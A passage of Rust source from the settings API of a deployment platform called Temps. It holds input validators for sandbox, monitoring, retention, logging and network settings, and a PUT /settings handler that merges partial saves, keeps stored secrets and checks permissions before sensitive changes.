            "agent_sandbox.max_sandboxes_per_user must be at least 1, or null for no cap"
                .to_string(),
        );
    }
    if let Some(days) = sandbox.stopped_sandbox_retention_days {
        if days > temps_config::MAX_STOPPED_SANDBOX_RETENTION_DAYS {
            return reject(format!(
                "agent_sandbox.stopped_sandbox_retention_days must be at most {} days, 0 to keep \
                 stopped sandboxes forever, or null for the default of {} (got {days})",
                temps_config::MAX_STOPPED_SANDBOX_RETENTION_DAYS,
                temps_config::DEFAULT_STOPPED_SANDBOX_RETENTION_DAYS
            ));
        }
    }
    Ok(())
}

/// Host-default sandbox backend accepted in platform settings. Selecting a
/// backend this host can't run is allowed (the settings page shows its
/// onboarding state); the agents plugin only routes to registered backends.
/// The stored form of the loopback JA4 header (ADR 066, D4), or a 400 that
/// says why the name was refused.
fn validate_loopback_ja4_header(value: Option<&str>) -> Result<Option<String>, Problem> {
    temps_config::normalize_loopback_ja4_header(value).map_err(|error| {
        ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail(format!("loopback_ja4_header: {error}"))
            .build()
    })
}

fn validate_sandbox_backend(backend: Option<&str>) -> Result<(), Problem> {
    let Some(backend) = backend.map(str::trim) else {
        return Ok(());
    };
    if matches!(backend, "docker" | "firecracker" | "microsandbox") {
        return Ok(());
    }
    Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
        .title("Invalid Sandbox Backend")
        .detail(format!(
            "sandbox_backend must be \"docker\", \"firecracker\" or \"microsandbox\", got \"{}\"",
            backend
        ))
        .build())
}

/// Rejects a scrape interval above `temps_config::MAX_SCRAPE_INTERVAL_SECS`
/// when the save changes it.
///
/// A value stored before the maximum existed is left alone: PUT merges stored
/// fields into the document, so rejecting it would make every unrelated save
/// fail over a field the client never touched. The scraper clamps such a value
/// at runtime and warns.
fn validate_scrape_interval_maximum(
    monitoring: &MonitoringSettings,
    stored: &MonitoringSettings,
) -> Result<(), Problem> {
    let requested = monitoring.scrape_interval_secs;
    if requested <= temps_config::MAX_SCRAPE_INTERVAL_SECS
        || requested == stored.scrape_interval_secs
    {
        return Ok(());
    }
    Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
        .detail(format!(
            "monitoring.scrape_interval_secs is {}, above the maximum of {} \
             seconds: windowed metrics such as the Postgres cache hit ratio \
             (last 15 minutes) need at least two scrapes inside their window",
            requested,
            temps_config::MAX_SCRAPE_INTERVAL_SECS
        ))
        .build())
}

fn validate_monitoring_settings(monitoring: &MonitoringSettings) -> Result<(), Problem> {
    if monitoring.scrape_interval_secs < 15 {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail("monitoring.scrape_interval_secs must be >= 15")
            .build());
    }
    if !(1..=30).contains(&monitoring.retention_raw_days) {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail("monitoring.retention_raw_days must be between 1 and 30")
            .build());
    }
    if !(7..=365).contains(&monitoring.retention_hourly_days) {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail("monitoring.retention_hourly_days must be between 7 and 365")
            .build());
    }
    if !(1..=10).contains(&monitoring.retention_daily_years) {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail("monitoring.retention_daily_years must be between 1 and 10")
            .build());
    }
    // `monitoring.clickhouse_url` is legacy, optional config: the runtime
    // builds the ClickHouse metrics store from the server's TEMPS_CLICKHOUSE_*
    // env configuration (`build_ch_metrics_store`), never from this setting.
    // Requiring it when store == ClickHouse made the store unswitchable from
    // the UI (which has no URL field) even on servers where ClickHouse is
    // fully configured. Validate the URL only when one is supplied; the
    // env-not-configured case is surfaced by `effective_metrics_store` and
    // the console's mismatch warning instead of a save-time rejection.
    if let Some(url) = monitoring
        .clickhouse_url
        .as_deref()
        .filter(|u| !u.trim().is_empty())
    {
        if url::Url::parse(url).is_err() {
            return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .detail("monitoring.clickhouse_url is not a valid URL")
                .build());
        }
    }
    Ok(())
}

/// Reject a bulk-activation anomaly factor outside the supported range.
///
/// `effective_bulk_anomaly_factor` clamps on read, so an out-of-range value
/// could never reach the worker — but silently clamping a write hides the
/// operator's mistake behind a settings page that echoes back `1000` while the
/// instance is really running at 50. Worse, it hides it in the one direction
/// that costs money: an operator who believes they widened the guard to 1000×
/// and did not is being lied to about their own spend ceiling. Rejecting keeps
/// the stored value and the effective value the same thing, which is the only
/// way the page can be trusted.
fn validate_bulk_activation_guards(cloud: &CloudSettings) -> Result<(), Problem> {
    let Some(factor) = cloud.telemetry_bulk_anomaly_factor else {
        // Unset is the documented default, not an out-of-range value.
        return Ok(());
    };
    if !factor.is_finite()
        || !(MIN_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR..=MAX_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR)
            .contains(&factor)
    {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Validation Error")
            .detail(format!(
                "cloud.telemetry_bulk_anomaly_factor must be between \
                 {MIN_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR} and \
                 {MAX_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR} (got {factor}). This is the multiple \
                 of its own estimate a project may ship before a bulk Temps Cloud activation \
                 stops it, so it is a tuning range and not an off switch. A project that needs a \
                 wider margin than {MAX_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR}x should be activated \
                 from the Cloud telemetry status card, which estimates it and shows the number \
                 before anything is sent."
            ))
            .value(
                "minimum",
                MIN_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR.to_string(),
            )
            .value(
                "maximum",
                MAX_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR.to_string(),
            )
            .build());
    }
    Ok(())
}

/// Confine *widening* the bulk-activation money guard to an instance operator.
///
/// Asymmetric on purpose, and the asymmetry is the whole point:
///
/// - **Narrowing** it (a smaller factor, a stricter guard) makes an activation
///   more likely to stop early with its cursor intact. The worst outcome is a
///   retry click, so ordinary `SettingsWrite` is the right bar — and requiring
///   more would mean an operator who spots a runaway bill cannot tighten the
///   guard without finding an administrator first.
/// - **Widening** it raises the ceiling on what a purchase-triggered activation
///   may spend with nobody confirming it. That is the same authority the
///   operator bulk-activation endpoints already reserve to an instance
///   administrator (`OtelWrite` + instance admin), and it would be incoherent
///   for `POST /bulk-jobs` to demand it while a `SettingsWrite` holder could
///   raise the ceiling on the very same spend through the settings document.
///
/// Scoped to this one field rather than to the endpoint: tightening the whole
/// settings PUT to instance-admin would break every unrelated caller that
/// legitimately holds `SettingsWrite`.
fn authorize_bulk_activation_guard_change(
    auth: &temps_auth::AuthContext,
    previous: BulkActivationGuards,
    next: BulkActivationGuards,
) -> Result<(), Problem> {
    if next.anomaly_factor <= previous.anomaly_factor || auth.is_instance_admin() {
        return Ok(());
    }
    Err(ErrorBuilder::new(StatusCode::FORBIDDEN)
        .type_("https://temps.sh/probs/insufficient-permissions")
        .title("Instance Administrator Required")
        .detail(format!(
            "Raising cloud.telemetry_bulk_anomaly_factor from {} to {} widens the byte budget a \
             bulk Temps Cloud telemetry activation may spend on a project before it stops, on a \
             path that spends without a human confirming it. Loosening that guard is restricted \
             to an instance administrator, the same bar the bulk activation endpoints \
             themselves use. Lowering it, or leaving it alone, needs only settings:write.",
            previous.anomaly_factor, next.anomaly_factor
        ))
        .value("required_role", temps_auth::Role::PlatformAdmin.to_string())
        .value("user_role", auth.effective_role.to_string())
        .value(
            "current_anomaly_factor",
            previous.anomaly_factor.to_string(),
        )
        .value("requested_anomaly_factor", next.anomaly_factor.to_string())
        .build())
}

fn validate_analytics_retention(
    retention: &temps_config::AnalyticsRetentionSettings,
) -> Result<(), Problem> {
    if let Some((field, days)) = retention.out_of_range() {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail(format!(
                "analytics_retention.{field} must be between {} and {} days (got {days}); \
                 use null to keep the data",
                temps_core::MIN_ANALYTICS_RETENTION_DAYS,
                temps_core::MAX_ANALYTICS_RETENTION_DAYS,
            ))
            .build());
    }
    Ok(())
}

fn validate_observability_retention(
    retention: &ObservabilityRetentionSettings,
) -> Result<(), Problem> {
    let values = [
        ("proxy_logs_days", retention.proxy_logs_days),
        ("otel_spans_days", retention.otel_spans_days),
        ("otel_logs_days", retention.otel_logs_days),
        ("otel_metrics_days", retention.otel_metrics_days),
        ("container_logs_days", retention.container_logs_days),
    ];
    for (field, days) in values {
        if !(1..=3650).contains(&days) {
            return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .detail(format!(
                    "observability_retention.{field} must be between 1 and 3650"
                ))
                .build());
        }
    }
    Ok(())
}

/// Reject out-of-range geolocation knobs instead of silently clamping them, so
/// an admin who types `0` is told the value was not applied rather than
/// discovering later that the job runs hourly.
///
/// `None` is valid and means "use the default", which is how the field is
/// cleared.
/// Collected-log budgets (ADR-046): the read cache and the per-container
/// head buffer are applied at runtime, so an absurd value must be rejected
/// here rather than silently clamped later.
fn validate_container_log_budgets(
    logs: &temps_config::ContainerLogSettings,
) -> Result<(), Problem> {
    if !(64..=1_048_576).contains(&logs.cache_mb) {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail("container_logs.cache_mb must be between 64 and 1048576 (1 TiB)")
            .build());
    }
    if !(1..=256).contains(&logs.head_buffer_mb) {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail("container_logs.head_buffer_mb must be between 1 and 256")
            .build());
    }
    if logs.ingest_lines_per_sec > temps_config::ContainerLogSettings::MAX_INGEST_LINES_PER_SEC {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail(format!(
                "container_logs.ingest_lines_per_sec must be between 0 (no limit) and {}, got {}",
                temps_config::ContainerLogSettings::MAX_INGEST_LINES_PER_SEC,
                logs.ingest_lines_per_sec
            ))
            .build());
    }
    if logs.ingest_kib_per_sec > temps_config::ContainerLogSettings::MAX_INGEST_KIB_PER_SEC {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail(format!(
                "container_logs.ingest_kib_per_sec must be between 0 (no limit) and {}, got {}",
                temps_config::ContainerLogSettings::MAX_INGEST_KIB_PER_SEC,
                logs.ingest_kib_per_sec
            ))
            .build());
    }
    Ok(())
}

/// Upper bound on trusted private network entries. A handful of CIDRs covers
/// any real LAN/overlay layout; the cap keeps the per-request check trivial.
const MAX_TRUSTED_PRIVATE_NETWORKS: usize = 64;

/// Validate the trusted private networks and rewrite them to their canonical
/// CIDR form (`10.1.2.3/16` becomes `10.1.0.0/16`, a bare address gets `/32`
/// or `/128`), dropping blanks and duplicates so the stored list and the
/// audit record show exactly what is enforced.
fn normalize_trusted_private_networks(networks: &mut Vec<String>) -> Result<(), Problem> {
    let parsed =
        temps_core::url_validation::parse_trusted_private_networks(networks).map_err(|error| {
            ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .title("Invalid Trusted Private Network")
                .detail(format!(
                    "trusted_private_networks: {error}. Nothing was saved."
                ))
                .build()
        })?;

    let mut normalized: Vec<String> = Vec::with_capacity(parsed.len());
    for network in parsed {
        let canonical = network.to_string();
        if !normalized.contains(&canonical) {
            normalized.push(canonical);
        }
    }

    if normalized.len() > MAX_TRUSTED_PRIVATE_NETWORKS {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Too Many Trusted Private Networks")
            .detail(format!(
                "trusted_private_networks has {} entries; at most {} are allowed. Use \
                 broader CIDRs (for example 10.0.0.0/8) instead of individual hosts.",
                normalized.len(),
                MAX_TRUSTED_PRIVATE_NETWORKS
            ))
            .build());
    }

    *networks = normalized;
    Ok(())
}

fn validate_otel_ingest_settings(otel: &temps_config::OtelIngestSettings) -> Result<(), Problem> {
    if otel.rate_limit_requests == 0 {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Invalid OTel Ingest Settings")
            .detail(
                "otel_ingest.rate_limit_requests must be at least 1 (got 0); a zero limit would \
                 reject every OTLP request",
            )
            .value("field", "otel_ingest.rate_limit_requests")
            .build());
    }
    if otel.rate_limit_window_secs == 0 {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Invalid OTel Ingest Settings")
            .detail("otel_ingest.rate_limit_window_secs must be at least 1 second (got 0)")
            .value("field", "otel_ingest.rate_limit_window_secs")
            .build());
    }
    Ok(())
}

/// Refuse error spool caps that would leave ingest with no room to accept an
/// event or no digester to write one. The bounds match
/// [`temps_config::ErrorIngestSettings::clamped`].
fn validate_error_ingest_settings(
    settings: &temps_config::ErrorIngestSettings,
) -> Result<(), Problem> {
    if settings == &settings.clamped() {
        return Ok(());
    }
    Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
        .title("Invalid Error Ingest Settings")
        .detail(format!(
            "error_ingest is out of range (spool_max_bytes >= 1048576 (got {}), \
             spool_max_inflight_bytes >= 65536 (got {}), batch_events 1-5000 (got {}), \
             batch_max_age_ms 50-60000 (got {}), concurrency 1-32 (got {}), max_attempts 1-100 \
             (got {}))",
            settings.spool_max_bytes,
            settings.spool_max_inflight_bytes,
            settings.batch_events,
            settings.batch_max_age_ms,
            settings.concurrency,
            settings.max_attempts
        ))
        .value("field", "error_ingest")
        .build())
}

fn validate_backup_executor_settings(
    backup: &temps_config::BackupExecutorSettings,
) -> Result<(), Problem> {
    let max = temps_config::MAX_BACKUP_EXECUTOR_MAX_CONCURRENT;
    if backup.max_concurrent == 0 || backup.max_concurrent > max {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Invalid Backup Executor Settings")
            .detail(format!(
                "backup_executor.max_concurrent must be between 1 and {max} (got {})",
                backup.max_concurrent
            ))
            .value("field", "backup_executor.max_concurrent")
            .build());
    }
    Ok(())
}

fn validate_geo_settings(geo: &temps_config::GeoSettings) -> Result<(), Problem> {
    if let Some(hours) = geo.refresh_interval_hours {
        if !(temps_config::MIN_GEO_REFRESH_INTERVAL_HOURS
            ..=temps_config::MAX_GEO_REFRESH_INTERVAL_HOURS)
            .contains(&hours)
        {
            return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .title("Invalid Geolocation Refresh Interval")
                .detail(format!(
                    "geo.refresh_interval_hours must be between {} and {} (got {}); leave it \
                     empty to use the default of {} hours",
                    temps_config::MIN_GEO_REFRESH_INTERVAL_HOURS,
                    temps_config::MAX_GEO_REFRESH_INTERVAL_HOURS,
                    hours,
                    temps_config::DEFAULT_GEO_REFRESH_INTERVAL_HOURS,
                ))
                .build());
        }
    }

    if let Some(days) = geo.stale_lookup_days {
        if !(temps_config::MIN_GEO_STALE_LOOKUP_DAYS..=temps_config::MAX_GEO_STALE_LOOKUP_DAYS)
            .contains(&days)
        {
            return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .title("Invalid Geolocation Staleness Window")
                .detail(format!(
                    "geo.stale_lookup_days must be between {} and {} (got {}); leave it empty to \
                     use the default of {} days",
                    temps_config::MIN_GEO_STALE_LOOKUP_DAYS,
                    temps_config::MAX_GEO_STALE_LOOKUP_DAYS,
                    days,
                    temps_config::DEFAULT_GEO_STALE_LOOKUP_DAYS,
                ))
                .build());
        }
    }

    Ok(())
}

/// Normalize the edge target: trim whitespace and treat an empty string as
/// `None` so an operator clearing the field disables DNS record sync.
fn normalize_edge_target(settings: &mut AppSettings) {
    if let Some(value) = settings.edge_target.take() {
        let trimmed = value.trim().to_string();
        if !trimmed.is_empty() {
            settings.edge_target = Some(trimmed);
        }
    }
}

/// Fill only absent object fields; arrays, scalars and explicit nulls are
/// replacement values supplied by the caller, never silently merged.
fn fill_omitted_settings(submitted: &mut serde_json::Value, stored: serde_json::Value) {
    if let (Some(submitted), serde_json::Value::Object(stored)) =
        (submitted.as_object_mut(), stored)
    {
        for (key, value) in stored {
            match submitted.get_mut(&key) {
                Some(submitted_value) => fill_omitted_settings(submitted_value, value),
                None => {
                    submitted.insert(key, value);
                }
            }
        }
    }
}

/// Remove `expected_revision` from a `PUT /settings` body: a string, or
/// absent/null for an unconditional save.
fn take_expected_revision(body: &mut serde_json::Value) -> Result<Option<String>, Problem> {
    let Some(value) = body
        .as_object_mut()
        .and_then(|fields| fields.remove("expected_revision"))
    else {
        return Ok(None);
    };
    match value {
        serde_json::Value::Null => Ok(None),
        serde_json::Value::String(revision) => Ok(Some(revision)),
        other => Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Invalid Settings Payload")
            .detail(format!(
                "`expected_revision` must be the `revision` string from GET /settings, not {other}. Nothing was saved."
            ))
            .value("field", "expected_revision")
            .build()),
    }
}

/// Update application settings
#[utoipa::path(
    tag = "Settings",
    put,
    path = "/settings",
    request_body = UpdateSettingsRequest,
    responses(
        (status = 200, description = "Settings updated successfully", body = SettingsUpdateResponse),
        (status = 401, description = "Unauthorized"),
        (status = 400, description = "Bad request - invalid settings"),
        (status = 409, description = "`expected_revision` is stale (the settings changed since they were read), the settings kept changing while a save without one was applied, the public ingress hostname is in use, or the save changes the external URL and approvals were turned on after it was checked (`APPROVAL_NOW_REQUIRED`); nothing was saved"),
        (status = 403, description = "Insufficient permissions, or the new default for deployments' API access gives more than the caller holds; nothing was saved"),
        (status = 428, description = "Loosening a sign-in rule, or giving the deployments of new projects more API access, needs the second factor on this installation; nothing was saved"),
        (status = 500, description = "Internal server error")
    ),
    security(
        ("bearer_auth" = [])
    )
)]
async fn update_settings(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
    Extension(metadata): Extension<RequestMetadata>,
    Json(mut body): Json<serde_json::Value>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsWrite);

    // Not a setting: the optimistic-concurrency precondition (#2081).
    let expected_revision = take_expected_revision(&mut body)?;

    // A client that disconnects must not separate the write from its audit
    // records.
    let saved = temps_auth::run_to_completion("save the settings", async move {
        save_settings_as_stored(&auth, &app_state, &metadata, body, expected_revision).await
    })
    .await?;
    Ok((StatusCode::OK, Json(saved)))
}

/// A client sends only the fields it changes; the rest are filled from the
/// stored settings. When another save lands between that read and this write,
/// the fill would put its fields back as they were (two operators each
/// flipping one hardening switch would undo each other), so the service
/// refuses it and the request is merged, validated and authorized again from
/// the settings as they are now.
async fn save_settings_as_stored(
    auth: &temps_auth::AuthContext,
    app_state: &SettingsState,
    metadata: &RequestMetadata,
    body: serde_json::Value,
    expected_revision: Option<String>,
) -> Result<SettingsUpdateResponse, Problem> {
    for attempt in 1..=SETTINGS_SAVE_ATTEMPTS {
        match save_settings(
            auth,
            app_state,
            metadata,
            body.clone(),
            expected_revision.clone(),
        )
        .await
        {
            Ok(saved) => return Ok(saved),
            Err(SettingsSaveError::Refused(problem)) => return Err(*problem),
            Err(SettingsSaveError::MergeBaseMoved) => {
                info!(
                    attempt,
                    "Platform settings changed while a save was being prepared; merging it again"
                );
            }
        }
    }
    warn!(
        attempts = SETTINGS_SAVE_ATTEMPTS,
        "Gave up a settings save: the settings kept changing while it was being prepared"
    );
    Err(ErrorBuilder::new(StatusCode::CONFLICT)
        .title("Settings Kept Changing")
        .detail(format!(
            "The platform settings were saved by someone else each of the \
             {SETTINGS_SAVE_ATTEMPTS} times this change was applied to them. Nothing was \
             saved. Try again."
        ))
        .build())
}

/// How many times a settings save is merged onto the stored settings before
/// giving up. Each failed one means another save succeeded.
const SETTINGS_SAVE_ATTEMPTS: usize = 5;

/// Why one attempt at a settings save wrote nothing.
enum SettingsSaveError {
    /// The settings changed between reading them and writing: merge again.
    MergeBaseMoved,
    Refused(Box<Problem>),
}

impl From<Problem> for SettingsSaveError {
    fn from(problem: Problem) -> Self {
        Self::Refused(Box::new(problem))
    }
}

/// One attempt at a settings save: reads the stored settings, merges `body`
/// onto them, validates and authorizes the result, and writes it unless the
/// settings changed meanwhile. Nothing outside the transaction happens (no
/// audit record, no route reload) unless the write succeeded.
async fn save_settings(
    auth: &temps_auth::AuthContext,
    app_state: &SettingsState,
    metadata: &RequestMetadata,
    mut body: serde_json::Value,
    expected_revision: Option<String>,
) -> Result<SettingsUpdateResponse, SettingsSaveError> {
    // Taken as raw JSON first, and only then turned into an `AppSettings`,
    // because which `cloud.*` keys the client sent is information
    // `#[serde(default)]` destroys: it cannot be recovered from the
    // deserialized document. See `CloudFieldsSent`.
    // Dedicated SystemAdmin plugin endpoint owns this consent. Strip it from
    // generic SettingsWrite requests, including full-document round trips.
    discard_plugin_reporting_consent(&mut body);
    // Capture presence before omitted fields are filled from the cached GET.
    let trusted_private_networks_sent = body.get("trusted_private_networks").is_some();
    let trusted_proxy_cidrs_sent = body.get("trusted_proxy_cidrs").is_some();
    let cloud_fields_sent = CloudFieldsSent::from_settings_body(&body);
    let node_failover_sent =
        SettingsWritePresence::from_settings_body(&body).node_failover_after_secs_sent();
    let registry_password_sent = registry_password_sent(&body);
    let mut settings: AppSettings =
        serde_path_to_error::deserialize(body.clone()).map_err(|e| {
            let field = e.path().to_string();
            ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .title("Invalid Settings Payload")
                .detail(format!(
                    "The settings document could not be read at `{}`: {}. Nothing was saved.",
                    field,
                    e.into_inner()
                ))
                .value("field", field)
                .build()
        })?;

    // ADR-042 §6.3: the money guard on bulk Temps Cloud activation. Validated,
    // authorized and captured here — before any other field is touched — for
    // three reasons that all need the *previous* value, which a completed save
    // can no longer produce: an out-of-range factor is refused rather than
    // silently clamped, widening it needs the same instance-admin bar the bulk
    // activation endpoints use, and the change is recorded as its own audit
    // event with both sides.
    //
    // Validated against what the client actually sent, before anything is
    // merged in from the DB: a stored value that predates a range change, or
    // was hand-edited, must not make every unrelated save fail with a message
    // about a field the client never mentioned. `effective_*` clamps such a row
    // on read.
    //
    // A read failure aborts the save. Proceeding would mean applying a
    // possibly-widened spend ceiling with neither the check nor the record that
    // are supposed to accompany it.
    validate_bulk_activation_guards(&settings.cloud)?;
    // The document omitted fields and masked secrets are filled from: read
    // now, not from the cache, which may be seconds old or predate another
    // process's save; the service refuses a revision-checked save whose base
    // the locked row has moved past.
    let stored_settings = match app_state.config_service.get_settings_uncached().await {
        Ok(current) => current,
        Err(e) => {
            error!(
                "Could not read the current Temps Cloud bulk activation guard settings; \
                 aborting settings save: {}",
                e
            );
            return Err(ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .title("Settings Save Aborted")
                .detail(format!(
                    "Could not read the current Temps Cloud settings, so a change to the bulk \
                     activation guards could be neither authorized nor recorded, and the fields \
                     this client did not send could not be preserved; the save was aborted \
                     rather than applied unchecked. Retry the save; if this persists, check \
                     database connectivity: {}",
                    e
                ))
                .build()
                .into());
        }
    };

    // PUT accepts partial documents: omitted fields retain their stored values,
    // including nested settings. Explicit nulls still go through typed validation.
    let stored_body = serde_json::to_value(&stored_settings).map_err(|error| {
        ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
            .title("Settings Save Aborted")
            .detail(format!(
                "Could not serialize current settings for a partial update: {error}"
            ))
            .build()
    })?;
    fill_omitted_settings(&mut body, stored_body);
    settings = serde_path_to_error::deserialize(body).map_err(|error| {
        ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Invalid Settings Payload")
            .detail(format!(
                "Could not read merged settings at `{}`: {}. Nothing was saved.",
                error.path(),
                error.inner()
            ))
            .build()
    })?;
    settings.validate_session_lifetime().map_err(|message| {
        ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Invalid Settings Payload")
            .detail(format!("{message}. Nothing was saved."))
            .value("field", "session_lifetime_hours")
            .build()
    })?;
    settings.validate_session_idle().map_err(|message| {
        ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Invalid Settings Payload")
            .detail(format!("{message}. Nothing was saved."))
            .value("field", "session_idle_minutes")
            .build()
    })?;
    // As the service stores it, for the check and the audit record below.
    settings.settle_awaited_second_factor_rule(&stored_settings);
    // Otherwise a stolen session or key could switch the rules off instead of
    // meeting them.
    if stored_settings.sign_in_rules_relaxed_by(&settings) {
        temps_auth::require_sensitive_action(
            app_state.sensitive_action_authorizer.as_ref(),
            auth,
            temps_core::SensitiveAction::RelaxSignInRules,
        )
        .await?;
    }

    let default_access_change = DefaultAccessChange::between(&stored_settings, &settings);
    if let Some(change) = default_access_change {
        change
            .authorize(app_state.sensitive_action_authorizer.as_ref(), auth)
            .await?;
    }

    refuse_mfa_rule_by_someone_without_mfa(auth, &stored_settings, &settings)?;

    // Merge the `cloud` block *before* the guard comparison below, not after:
    // a save that never mentioned `cloud` is not a request to widen the spend
    // guard back to its default, and must be neither refused as one (403) nor
    // recorded as one in the audit log.
    preserve_cloud_settings_not_sent_by_every_client(
        &mut settings,
        &stored_settings,
        cloud_fields_sent,
        expected_revision.is_some(),
    );

    // An operator who flips cluster DNS has decided; a worker joining later
    // must not turn it back on.
    settings.cluster_dns = temps_config::ClusterDnsSettings::after_operator_save(
        &stored_settings.cluster_dns,
        &settings.cluster_dns,
    );

    // Checked on the merged document so a partial save that turns on one
    // provider while the other is stored as on is still caught.
    validate_delivery_defaults(&app_state.config_service, &stored_settings, &settings).await?;

    // ADR-136: password reset links point at this address, so whoever answers
    // there receives the tokens in them. The document is too large and too
    // often saved to wait for an approval; only a save that moves the address
    // is refused, and only while approvals are on. Compared as it would be
    // stored: the console sends an empty address when none is set.
    settings.external_url = sanitize_optional_url("External", settings.external_url)?;
    let stored_external_url =
        sanitize_optional_url("External", stored_settings.external_url.clone())
            .unwrap_or_else(|_| stored_settings.external_url.clone());
    let clearance = if settings.external_url != stored_external_url {
        temps_auth::second_person::require_unheld(
            app_state.sensitive_action_authorizer.as_ref(),
            auth,
            temps_core::SensitiveAction::ChangeExternalUrl,
            "Password reset links point at the external URL. Ask to turn second-person approvals \
             off with PUT /approvals/settings, which another administrator approves, change the \
             URL, then turn approvals on again. Every other setting can be saved as usual",
        )
        .await?
    } else {
        temps_core::Clearance::Settled
    };

    let previous_bulk_guards = BulkActivationGuards::from(&stored_settings.cloud);
    let next_bulk_guards = BulkActivationGuards::from(&settings.cloud);
    authorize_bulk_activation_guard_change(auth, previous_bulk_guards, next_bulk_guards)?;

    let previous_expose_platform_identity = stored_settings.expose_platform_identity();
    let previous_trust_loopback_forwarded_ip = stored_settings.trust_loopback_forwarded_ip();
    let previous_public_ingress_url = stored_settings.public_ingress_url.clone();

    // Whether this request asked to store, rotate, or clear the MaxMind
    // license key. Set inside the preservation block below (where the
    // write-only plaintext field is still intact) and consumed twice: by the
    // service, to decide whether the locked row's ciphertext wins, and by the
    // dedicated audit record after a successful save.
    // Merge sensitive sandbox/gateway/multi-node fields back from DB. The GET
    // endpoint strips encrypted credentials, shared secrets, and token hashes,
    // so any client round-trip would otherwise wipe them on save. We always
    // preserve them from the DB. Provider credentials are only changed through
    // the dedicated credential endpoint, never through this bulk PUT.
    // `console_version` is self-recorded state, written only by a starting
    // console process (ADR-017 Phase 3 skew detection) and never exposed in
    // the GET response. Always restore it from the DB so an operator's
    // settings save can neither overwrite it (spoofing the skew check) nor
    // silently wipe it (a GET-then-PUT round-trip carries no value →
    // `#[serde(default)]` → None). Done first, before any field is moved
    // out of `current_settings` below.
    preserve_self_recorded_fields(&mut settings, &stored_settings);
    preserve_omitted_security_fields(&mut settings, &stored_settings);
    settings.plugin_installation_reporting_enabled =
        stored_settings.plugin_installation_reporting_enabled;
    // Anonymous product telemetry consent is owned by the SystemAdmin-only
    // `PATCH /settings/telemetry` endpoint (audit-logged there).
    settings.anonymous_telemetry_enabled = stored_settings.anonymous_telemetry_enabled;
    // Written only by PATCH /settings/private-server.
    settings.private_server = stored_settings.private_server.clone();
    // The `cloud` block was already merged, further up: the ADR-042
    // guard authorization depends on the merged value, so it cannot
    // wait until here.

    // The dedicated credential endpoint is the only write path for
    // encrypted provider secrets and native-verification proof.
    preserve_provider_credential_proof(&mut settings, &stored_settings);
    // Geo: restore the refresh metadata only the refresh job may
    // write, then turn a newly submitted MaxMind license key into
    // ciphertext (blank preserves the stored one, exactly like the
    // email-provider credential fields). The plaintext field is
    // `skip_serializing`, so it cannot reach the settings row even if
    // this is ever bypassed — but it is consumed here regardless.
    //
    // The intent is captured *before* the write-only fields are
    // consumed and passed down to the service, which re-applies it
    // against the row it locks: `current_settings` here comes from the
    // 5s-cached snapshot, so the ciphertext preserved below may
    // already be stale by the time the row is locked.
    let geo_license_key_intent = settings.geo.license_key_intent();
    settings.geo.preserve_recorded_state(&stored_settings.geo);
    settings
        .geo
        .apply_license_key_update(&stored_settings.geo, app_state.encryption_service.as_ref())
        .map_err(|error| {
            // The error reports a cipher/encoding failure and never
            // echoes its input, so it is safe to surface verbatim.
            tracing::error!(%error, "Failed to encrypt the submitted MaxMind license key");
            ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .title("License Key Not Saved")
                .detail(format!(
                    "The MaxMind license key could not be encrypted, so the settings \
                     were not saved: {error}"
                ))
                .build()
        })?;
    // OTel S3 archive credentials follow the same write-only
    // pattern: a submitted plaintext is encrypted, blank keeps the
    // stored ciphertext, `clear_credentials` removes it, and any
    // ciphertext the client echoed back is discarded.
    settings
        .otel_ingest
        .s3_archive
        .apply_credential_update(
            &stored_settings.otel_ingest.s3_archive,
            app_state.encryption_service.as_ref(),
        )
        .map_err(|error| {
            tracing::error!(%error, "Failed to encrypt the submitted OTel S3 archive credentials");
            ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .title("OTel Archive Credentials Not Saved")
                .detail(format!(
                    "The OTel S3 archive credentials could not be encrypted, so the \
                     settings were not saved: {error}"
                ))
                .build()
        })?;
    preserve_masked_secrets(&mut settings, &stored_settings, node_failover_sent);
    require_password_for_another_registry(&settings, &stored_settings, registry_password_sent)?;

